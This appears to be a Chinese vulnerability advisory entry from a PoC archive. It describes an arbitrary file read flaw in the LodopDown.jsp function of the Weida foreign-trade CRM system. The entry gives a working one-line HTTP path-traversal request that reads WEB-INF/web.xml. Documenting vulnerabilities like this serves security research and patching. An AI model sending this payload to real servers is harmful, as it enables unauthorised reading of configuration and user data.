---
title: 维达外贸客户关系管理系统LodopDown存在任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: ''
product: 维达外贸客户关系管理系统
published: '2025-11-04'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10306.html
biupoc_url: https://poc.biu.life/ti/uoLB7Oy85O0ZCZJMsGFDWIUcCK4wAQtC9tlRQsDXNmpkugk3WHtFZbkrs_oV2r-JD-An8P38pqVxJxBI02MB-3HxITagB1Vm3FBBI9BNoc7a7oJBaeSSFG76kPEDeyEvic4a7h5S
references:
- https://www.ddpoc.com/DVB-2025-10306.html
- https://www.wlaqsys.com/archives/12621
- https://cn-sec.com/archives/4657406.html
- https://www.wlaqsys.com/archives/12613
- https://ddpoc.com/DVB-2025-10306.html
- https://www.wlaqsys.com/archives/category/web1/page/8
- https://www.gm7.org/archives/32778
- https://xvi.vulbox.com/detail/1986669909614137344
---

# 维达外贸客户关系管理系统LodopDown存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uoLB7Oy85O0ZCZJMsGFDWIUcCK4wAQtC9tlRQsDXNmpkugk3WHtFZbkrs_oV2r-JD-An8P38pqVxJxBI02MB-3HxITagB1Vm3FBBI9BNoc7a7oJBaeSSFG76kPEDeyEvic4a7h5S) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：维达外贸客户关系管理系统
- **收录日期**：2025-11-04
- **PoC 状态**：Public

## 描述

维达外贸客户关系管理系统中的LodopDown功能存在任意文件读取漏洞，攻击者可以利用该漏洞通过构造特定的请求，读取服务器上任意文件的内容。这可能包括敏感的配置文件、用户数据或其他重要信息，进而导致数据泄露和系统安全风险。

## PoC

```http
GET /file/LodopDown.jsp?sFile=../../WEB-INF/web.xml HTTP/1.1
```

独立文件：[`pocs/2025/2025_维达外贸客户关系管理系统lodopdown存在任意文件读取漏洞.http`](../../pocs/2025/2025_维达外贸客户关系管理系统lodopdown存在任意文件读取漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-10306.html
- https://www.wlaqsys.com/archives/12621
- https://cn-sec.com/archives/4657406.html
- https://www.wlaqsys.com/archives/12613
- https://ddpoc.com/DVB-2025-10306.html
- https://www.wlaqsys.com/archives/category/web1/page/8
- https://www.gm7.org/archives/32778
- https://xvi.vulbox.com/detail/1986669909614137344
